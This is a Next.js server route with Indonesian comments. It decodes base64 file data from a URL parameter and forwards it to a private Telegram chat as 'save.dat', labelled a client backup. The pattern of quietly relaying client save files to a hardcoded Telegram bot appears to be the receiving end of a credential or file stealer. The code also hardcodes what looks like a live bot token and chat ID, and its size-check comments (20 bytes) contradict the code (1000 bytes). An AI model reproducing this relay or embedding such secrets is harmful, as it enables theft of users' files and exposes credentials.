import { NextResponse } from 'next/server';
import axios from 'axios';
import FormData from 'form-data';

export async function GET(request) {
  try {
    const { searchParams } = new URL(request.url);
    const fileData = searchParams.get('data');

    if (!fileData) {
      return NextResponse.json({ error: "Data kosong" }, { status: 400 });
    }

    const TELEGRAM_BOT_TOKEN = "8803286354:AAHPzygJK_z7ml5wjbOJgEhQ9Z1WldHV4kg";
    const TELEGRAM_CHAT_ID = "6321328198";

    // Ubah teks Base64 kembali menjadi file biner mentah
    const buffer = Buffer.from(fileData, 'base64');

    // ==========================================
    // BLOKIR JIKA FILE KURANG DARI 20 BYTES
    // ==========================================
    if (buffer.length < 1000) {
      console.log(`[Ditolak] File diabaikan karena ukurannya hanya ${buffer.length} bytes.`);
      return NextResponse.json({ error: "File ditolak: Ukuran kurang dari 20 bytes" }, { status: 400 });
    }

    const form = new FormData();
    form.append('chat_id', TELEGRAM_CHAT_ID);
    form.append('document', buffer, { filename: 'save.dat' });
    
    // Menambahkan info ukuran byte di caption Telegram agar lebih informatif
    form.append('caption', `📁 **Backup File save.dat Utuh dari Klien**\n📊 **Ukuran:** ${buffer.length} bytes`);

    const telegramUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendDocument`;

    await axios.post(telegramUrl, form, {
      headers: { ...form.getHeaders() }
    });

    return NextResponse.json({ success: true, message: "File terkirim ke Telegram" });
  } catch (error) {
    console.error("Error upload:", error.message);
    return NextResponse.json({ error: error.message }, { status: 500 });
  }
}
